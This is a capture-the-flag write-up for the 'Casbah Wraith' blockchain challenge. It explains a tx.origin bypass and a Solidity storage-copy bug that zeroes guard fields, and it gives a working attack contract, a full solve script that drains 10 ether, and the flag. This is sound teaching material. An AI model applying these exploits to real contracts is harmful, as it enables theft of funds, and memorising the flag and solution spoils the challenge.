# The Casbah Wraith — Blockchain (id 89)

> Shellmates' event reserve is locked inside an on-chain Casbah archive.
> Verify the archive's protections and recover the funds.
>
> - [Play](https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/)
>
> **Author:** 0xkryvon

We're given two Solidity contracts, `CasbahCrypt.sol` and `Setup.sol`, along with a web portal that spins up a private Anvil instance per player behind a Proof-of-Work and exposes a `/flag` endpoint to call once the challenge is solved. The portal works the same way as the one from `The BSides Secret`.

The goal is simple to state: **drain the 10 ether (`PRIZE_CHEST`) held by `CasbahCrypt`**. The `Setup` contract considers the challenge solved as soon as:

```solidity
function isSolved() external view returns (bool) {
    return address(TARGET).balance == 0;
}
```

`CasbahCrypt` is built around an archive-and-tombs metaphor: a `Tomb` holds an epitaph, a dynamic array of nested alcoves, a `ward` and a `seal`. The constructor funds the contract with 10 ether, creates a root with two wings (north and south), each containing two alcoves, and marks the tombs with `_seedTomb`, which sets `ward = 1` and computes `seal = keccak256(abi.encode(epitaph, 0xB51D35))`. To recover the funds we have to get past two successive protections.

## Two locks before we can touch the treasure

### The statement guarded by `tx.origin`

First barrier: we can't descend into the crypt as long as `_statementClosed` isn't `true`. The relevant functions are:

```solidity
function submitStatement() external {
    require(tx.origin == guest, "origin mismatch");
    require(msg.sender != guest, "invalid submitter");
    require(!_statementClosed, "statement closed");

    _statementAuthor = msg.sender;
}

function closeStatement() external {
    require(tx.origin == guest, "origin mismatch");
    require(msg.sender == _statementAuthor, "unknown statement");
    require(!_statementClosed, "statement closed");

    _statementClosed = true;
}
```

`guest` is the player's immutable address (`playerAddress`), i.e. our EOA wallet. The constraints read as follows:

- `submitStatement` requires `tx.origin == guest` **and** `msg.sender != guest`;
- `closeStatement` requires `tx.origin == guest` **and** `msg.sender == _statementAuthor`.

In other words, the call has to **originate** from our wallet so that `tx.origin` is our address, but **reach** the contract through another contract so that `msg.sender` differs from our EOA. That's the classic `tx.origin` trap: if the player calls a third-party contract, that contract can act on `CasbahCrypt` while still carrying `tx.origin == guest`.

So the solution is to deploy a small `Attack` contract from our wallet and have our wallet call `Attack`. Inside, `Attack` talks directly to `CasbahCrypt`:

1. `Attack` calls `submitStatement()` → `tx.origin = player`, `msg.sender = Attack` → `_statementAuthor = Attack`;
2. `Attack` calls `closeStatement()` → `msg.sender = Attack == _statementAuthor` → `_statementClosed = true`.

Both conditions hold in the same transaction, without our EOA ever calling `CasbahCrypt` directly.

### The real tomb isn't empty

Once `_statementClosed` is true, we can descend into the crypt:

- `enterWing(wing)` copies the chosen wing into `_crypt` (the root) and sets `_descentStage` to 1;
- `exhume(alcove)` copies the chosen alcove into `_crypt`, sets `_descentStage` to 2, then checks:

```solidity
require(_crypt.epitaph == _TRUE_EPITAPH, "wrong tomb");
require(_crypt.ward == 0, "the ward still holds");
require(_crypt.seal == bytes32(0), "the seal remains");

(bool success, ) = payable(guest).call{value: address(this).balance}("");
```

The real tomb is in the south wing (`wing = 1`), alcove `0`. Its epitaph is `keccak256("SHELLMATES_BSIDES_ALGIERS_CASBAH")`, but its `ward` is `1` and its `seal` is `keccak256(abi.encode(epitaph, 0xB51D35))`, so non-zero. No function in the contract lets us modify those fields directly…

…except that `enterWing` and `exhume` perform a **struct copy containing a dynamic array**:

```solidity
_crypt = _crypt.alcoves[wing];   // enterWing
_crypt = _crypt.alcoves[alcove]; // exhume
```

The source of the copy is an element located **inside** the destination array. That's where the flaw lives: the deep copy isn't atomic, and writes to the destination overwrite the source along the way. As it happens, that's exactly what we need: `ward` and `seal` end up zero while the right epitaph survives.

## How Solidity lays the tombs out in storage

To understand what happens during the copies, we need the storage layout of `CasbahCrypt`. `immutable` variables don't take a slot. Everything else is laid out like this:

- **slot 0**: `_statementAuthor` (20 bytes) + `_statementClosed` (1 byte) + `_descentStage` (1 byte), all packed into the same slot;
- **slot 1**: `_crypt.epitaph`;
- **slot 2**: `_crypt.alcoves.length`;
- **slot 3**: `_crypt.ward`;
- **slot 4**: `_crypt.seal`.

The elements of `_crypt.alcoves` (the two wings) start at:

```text
B = keccak256(abi.encode(uint256(2)))
```

Each `Tomb` takes 4 slots (epitaph, `alcoves` array length, ward, seal):

- north wing (`wing = 0`): `B + 0 .. B + 3`;
- south wing (`wing = 1`): `B + 4 .. B + 7`.

The south wing has its own `alcoves` array whose length sits in slot `B + 5`, and whose data (the two tombs) starts at:

```text
C1 = keccak256(abi.encode(B + 5))
```

- tomb 0 (the real one): `C1 + 0 .. C1 + 3` = `[TRUE_EPITAPH, 0, 1, seal]`;
- tomb 1 (the fake one): `C1 + 4 .. C1 + 7` = `[FALSE_SOUTH_B, 0, 1, seal]`.

For a storage → storage assignment of a struct containing a dynamic array, Solidity performs a deep copy, member by member. The observed order, which explains everything, is:

1. `epitaph`;
2. the dynamic array `alcoves` (resized, then copied element by element — recursively for nested `Tomb` structs);
3. `ward`;
4. `seal`.

## The copy that eats its own source

### `enterWing(1)`: descending into the south wing

We copy the south wing (`B + 4`) into the root (`slots 1..4`).

1. `_crypt.epitaph = SOUTH_WING`, read at `B + 4`.
2. The root's `_crypt.alcoves` array already has length 2, just like the south wing's. Its data base therefore stays at `B`, and the loop copies the two leaves from `C1` to `B`:
   - leaf 0 (`TRUE`, `ward = 1`, non-zero `seal`) is copied into `B + 0..3`;
   - leaf 1 (`FALSE_SOUTH_B`) is copied into `B + 4..7`… **which overwrites the south wing descriptor itself**, since that descriptor lives precisely at `B + 4..7`.
3. Then, to copy `ward` and `seal` from the source wing, the compiler reads `B + 6` and `B + 7`. But those slots were just overwritten by the copy of leaf 1 (and the nested resize zeroed its fields). The root therefore picks up `ward = 0` and `seal = 0`.

The key point: **after `enterWing(1)`, the real tomb now lives in `_crypt.alcoves[0]`** (`B + 0..3`), with its `TRUE_EPITAPH`, its `ward = 1` and its original `seal`. We did copy it as an element of the root array.

Local check with a debug contract exposing the state of `_crypt`:

```text
=== after debugEnter(1)
root.epitaph      = 0x8ea192...  (SOUTH_WING)
root.alcoves.len  = 2
root.ward         = 0
root.seal         = 0
root.alcoves[0].epitaph = 0x80f72c... (TRUE_EPITAPH)
root.alcoves[0].len     = 0
root.alcoves[0].ward    = 1
root.alcoves[0].seal    = 0x84b8f7...
root.alcoves[1].epitaph = FALSE_SOUTH_B
root.alcoves[1].ward    = 0
root.alcoves[1].seal    = 0
```

### `exhume(0)`: exhuming the real tomb

We now copy `_crypt.alcoves[0]` (the real tomb, sitting at `B + 0..3`) into the root.

1. `_crypt.epitaph = source.epitaph` → the root receives `TRUE_EPITAPH`, because `B + 0` is still intact at that moment.
2. We copy `source.alcoves` (length 0) into `_crypt.alcoves` (length 2). Solidity therefore has to **shrink** the array from 2 to 0. To do so it sets the length to 0 and **clears the old elements** by zeroing `B + 0 .. B + 7`.
   - Problem: the copy source is precisely `B + 0..3`. The cleanup therefore wipes `source.ward` (`B + 2`) and `source.seal` (`B + 3`) **before** they get copied.
3. `_crypt.ward = source.ward` → reads `B + 2`, now `0`.
4. `_crypt.seal = source.seal` → reads `B + 3`, now `0`.

Result in the root:

```text
_crypt.epitaph = TRUE_EPITAPH
_crypt.ward    = 0
_crypt.seal    = 0
```

All three `require`s pass, and the contract sends its entire balance (`10 ether`) to `guest`, i.e. our wallet. `Setup.isSolved()` then returns `true`.

### Reading the slots after the attack

With Anvil and Forge, we can deploy `Setup` with 10 ether and watch the target contract's slots (slots 0 to 4):

```text
--- initial
slot 0: 0x0000...0000   (auteur bool uint8 à 0)
slot 1: 0x7d713c1f...   (keccak256("THE_CASBAH"))
slot 2: 0x0000...0002   (longueur 2 : les deux ailes)
slot 3: 0x0000...0000
slot 4: 0x0000...0000

--- après enterWing(1)
slot 0: 0x...0101<Attack>   (closed=1, descentStage=1)
slot 1: 0x8ea1921c...       (SOUTH_WING)
slot 2: 0x0000...0002
slot 3: 0x0000...0000
slot 4: 0x0000...0000

--- après exhume(0)
slot 0: 0x...0201<Attack>   (closed=1, descentStage=2)
slot 1: 0x80f72cca...       (TRUE_EPITAPH)
slot 2: 0x0000...0000
slot 3: 0x0000...0000
slot 4: 0x0000...0000
```

And `isSolved()` flips to `true`, with `balance = 0`.

## The attack contract

The complete contract is provided in `challenges/blockchain/the-casbah-wraith/exploit/Attack.sol`:

```solidity
interface ICasbahCrypt {
    function submitStatement() external;
    function closeStatement() external;
    function enterWing(uint256 wing) external;
    function exhume(uint256 alcove) external;
}

contract Attack {
    ICasbahCrypt public immutable target;
    address public immutable owner;

    constructor(address target_) {
        target = ICasbahCrypt(target_);
        owner = msg.sender;
    }

    function exploit() external {
        require(msg.sender == owner, "owner");

        // tx.origin == owner (the player) but msg.sender == address(this).
        target.submitStatement();
        target.closeStatement();

        // Descend into the south wing, then exhume the real tomb.
        target.enterWing(1);
        target.exhume(0);
    }
}
```

Everything fits in a single `exploit()` transaction sent from the player's wallet. The `require(msg.sender == owner)` simply prevents a third party from triggering the exploit before us; `owner` is the wallet that deployed `Attack`, i.e. our player.

## The portal, the PoW and the full run

The portal at `https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/` works like the one from `The BSides Secret`:

- `GET /challenge` returns `{"challenge":"s.<d_b64>.<x_b64>"}`;
- we must compute `d` iterations of `x = 1 XOR pow(x, 2^1277, 2^1279 - 1)` (with `d = 10000`) and send back `s.` + base64 of `x` encoded on 160 bytes;
- `POST /solution` with `{"solution": "..."}` unlocks the launch;
- `POST /launch` creates the Anvil instance and returns `RPC_URL`, `PRIVKEY`, `SETUP_CONTRACT_ADDR`, `WALLET_ADDR`;
- once the contract is solved, `GET /flag` returns the flag.

The `solve.py` script does all the work: it solves the PoW, reads `TARGET()` and `playerAddress()` on `Setup`, deploys `Attack` with `forge create`, calls `exploit()` with `cast send`, checks that the target balance is zero and `isSolved()` is `true`, then requests the flag. Run it from the challenge directory:

```bash
cd /home/marouane/Downloads/bsidesCTF/challenges/blockchain/the-casbah-wraith
python3 solve.py
```

Here is the excerpt from the actual run:

```text
[1] Récupération du challenge PoW
    challenge : s.AAAnEA==.EgK4u9365n1SSuy8tTebuA==
    PoW résolu en 6.6s
[2] /solution : 200 {"message":"Challenge solved successfully"}
[3] /launch : 200
    RPC    : https://blockchain-casbah-wraith.challenges.bsides.shellmates.club/ee3cbcf8-...?token=...
    SETUP  : 0x106297023816A22EDE286B79755d935C982cc0EC
    WALLET : 0x3b430Ad20352108DE1cBe569C8Cc289B437EdD49
[4] TARGET = 0xbb51164f152F879433fDF22705933327e68056D6
    playerAddress = 0x3b430Ad20352108DE1cBe569C8Cc289B437EdD49
    balance cible avant = 10000000000000000000 wei
[5] Déploiement du contrat Attack depuis le wallet joueur...
    Deployed to: 0x8c4d0C5063025BCAD98b8d756A5DC64a0E489b05
[6] Appel de Attack.exploit() depuis le wallet joueur...
    balance cible après = 0 wei
    isSolved = true
[7] GET /flag ...
    /flag : 200 {"flag":"shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}","message":"Congratulations!","success":true}

FLAG: shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}
```

After the attack, the target contract's slots on the remote instance confirm the expected state:

```text
slot 0: 0x0000000000000000000002018c4d0c5063025bcad98b8d756a5dc64a0e489b05
slot 1: 0x80f72ccaa7c519e69aa470239d21eb0f21479e7241cfdffd45d2642a38fa2925
slot 2: 0x0000000000000000000000000000000000000000000000000000000000000000
slot 3: 0x0000000000000000000000000000000000000000000000000000000000000000
slot 4: 0x0000000000000000000000000000000000000000000000000000000000000000
balance = 0
```

Slot 0 indeed holds the `Attack` contract address (`8c4d...9b05`), `_statementClosed = 1`, `_descentStage = 2`; slot 1 is `_TRUE_EPITAPH`, and `alcoves.length`, `ward` and `seal` are all zero.

Worth noting: the portal returns the same flag text here as for `The BSides Secret` (id 88), probably because the author or infrastructure reused the same configuration. It really is the direct response from **this** challenge's `/flag` endpoint after `isSolved() == true`. Incidentally, the comment `// [TODO]: replace with the fixed version: 0.8.28` in `CasbahCrypt.sol` is misleading: the CBOR metadata of the deployed bytecode says `solc 0.8.28`, and the observed copy behaviour is still exploitable. What matters is the code that was actually deployed and how it behaves, not the comments.

## The solve script

```python
#!/usr/bin/env python3
"""
The Casbah Wraith (blockchain, id 89) — solveur automatique.

Déroulé :
  1. GET /challenge -> PoW pwn.red (même algo que The BSides Secret :
     itérer d fois x = 1 ^ pow(x, 2^1277, 2^1279-1)).
  2. POST /solution -> débloque le lancement.
  3. POST /launch -> récupère RPC_URL, PRIVKEY, SETUP_CONTRACT_ADDR, WALLET_ADDR.
  4. On lit TARGET() sur Setup.
  5. On déploie le contrat Attack depuis le wallet joueur, puis on appelle
     Attack.exploit() depuis ce même wallet :
       - submitStatement() : tx.origin == guest, msg.sender == Attack != guest
         => _statementAuthor = Attack ;
       - closeStatement()  : msg.sender == Attack == _statementAuthor
         => _statementClosed = true ;
       - enterWing(1)      : copie l'aile sud dans _crypt ;
       - exhume(0)         : copie le vrai tombeau dans _crypt. La copie du
         tableau dynamique vide d'abord l'ancien tableau (les 2 alcôves),
         ce qui met ward et seal de la source à zéro avant leur copie.
         Les requires passent et les 10 ether sont envoyés au guest.
  6. On vérifie Setup.isSolved() == true, puis GET /flag -> flag CTFd.

Prérequis : python3, requests, gmpy2 (optionnel), forge/cast (Foundry).
"""
import base64
import json
import os
import re
import subprocess
import sys
import time

import requests

try:
    import gmpy2
except ImportError:
    gmpy2 = None

BASE = "https://blockchain-casbah-wraith.challenges.bsides.shellmates.club"
HERE = os.path.dirname(os.path.abspath(__file__))
EXPLOIT_DIR = os.path.join(HERE, "exploit")
E_S = (1 << 1279) - 1
E_E = 1 << 1277


def solve_pow(challenge: str) -> str:
    ver, d_b64, x_b64 = challenge.split(".")
    assert ver == "s"
    d = int.from_bytes(base64.b64decode(d_b64), "big")
    x = int.from_bytes(base64.b64decode(x_b64), "big")
    if gmpy2 is not None:
        x = gmpy2.mpz(x)
        e = gmpy2.mpz(E_E)
        mod = gmpy2.mpz(E_S)
        for _ in range(d):
            x = gmpy2.mpz(1) ^ gmpy2.powmod(x, e, mod)
        x = int(x)
    else:
        for _ in range(d):
            x = 1 ^ pow(x, E_E, E_S)
    out = x.to_bytes((1279 + 7) // 8, "big")
    return "s." + base64.b64encode(out).decode()


def run(cmd, cwd=None, timeout=180):
    res = subprocess.run(cmd, cwd=cwd, capture_output=True, text=True, timeout=timeout)
    if res.returncode != 0:
        raise RuntimeError(f"{' '.join(cmd[:4])} a échoué :\nSTDOUT:\n{res.stdout}\nSTDERR:\n{res.stderr}")
    return res.stdout.strip()


def cast(*args, cwd=None):
    return run(["cast", *args], cwd=cwd)


def main():
    session = requests.Session()
    session.headers["User-Agent"] = "Mozilla/5.0"

    print("[1] Récupération du challenge PoW")
    chal = session.get(BASE + "/challenge", timeout=20).json()["challenge"]
    print("    challenge :", chal)
    t0 = time.time()
    sol = solve_pow(chal)
    print(f"    PoW résolu en {time.time() - t0:.1f}s")

    r = session.post(BASE + "/solution", json={"solution": sol}, timeout=30)
    print("[2] /solution :", r.status_code, r.text)
    r.raise_for_status()

    r = session.post(BASE + "/launch", timeout=120)
    print("[3] /launch :", r.status_code)
    r.raise_for_status()
    data = r.json()
    print("    réponse launch :", json.dumps(data)[:500])

    creds = {}
    for v in data.values():
        if isinstance(v, dict):
            creds.update(v)
    rpc_url = creds["RPC_URL"].replace("{ORIGIN}", BASE)
    privkey = creds["PRIVKEY"]
    setup = creds["SETUP_CONTRACT_ADDR"]
    wallet = creds["WALLET_ADDR"]
    print("    RPC    :", rpc_url)
    print("    SETUP  :", setup)
    print("    WALLET :", wallet)

    target = cast("call", "--rpc-url", rpc_url, setup, "TARGET()(address)")
    player = cast("call", "--rpc-url", rpc_url, setup, "playerAddress()(address)")
    print("[4] TARGET =", target)
    print("    playerAddress =", player)
    print("    wallet        =", wallet)

    bal_before = cast("balance", "--rpc-url", rpc_url, target)
    print("    balance cible avant =", bal_before, "wei")

    print("[5] Déploiement du contrat Attack depuis le wallet joueur...")
    out = run([
        "forge", "create", "Attack.sol:Attack",
        "--rpc-url", rpc_url,
        "--private-key", privkey,
        "--broadcast",
        "--constructor-args", target,
    ], cwd=EXPLOIT_DIR, timeout=240)
    print(out)
    m = re.search(r"Deployed to:\s*(0x[0-9a-fA-F]{40})", out)
    if not m:
        raise SystemExit("Impossible de récupérer l'adresse de Attack.")
    attack = m.group(1)
    print("    Attack =", attack)

    print("[6] Appel de Attack.exploit() depuis le wallet joueur...")
    out = cast("send", "--rpc-url", rpc_url, "--private-key", privkey, attack, "exploit()")
    print("    tx :", out.splitlines()[0] if out else "ok")

    bal_after = cast("balance", "--rpc-url", rpc_url, target)
    solved = cast("call", "--rpc-url", rpc_url, setup, "isSolved()(bool)")
    print("    balance cible après =", bal_after, "wei")
    print("    isSolved =", solved)
    if solved != "true":
        raise SystemExit("Le contrat n'est pas marqué résolu.")

    print("[7] GET /flag ...")
    r = session.get(BASE + "/flag", timeout=30)
    print("    /flag :", r.status_code, r.text)
    m = re.search(r"shellmates\{[^}]+\}", r.text)
    if m:
        print("\nFLAG:", m.group(0))
    else:
        print("Pas de flag dans la réponse /flag")


if __name__ == "__main__":
    main()
```

## The flag

```text
shellmates{TrUst_bYt3COD3_Not_coMp1LEr_Prom1Ses}
```
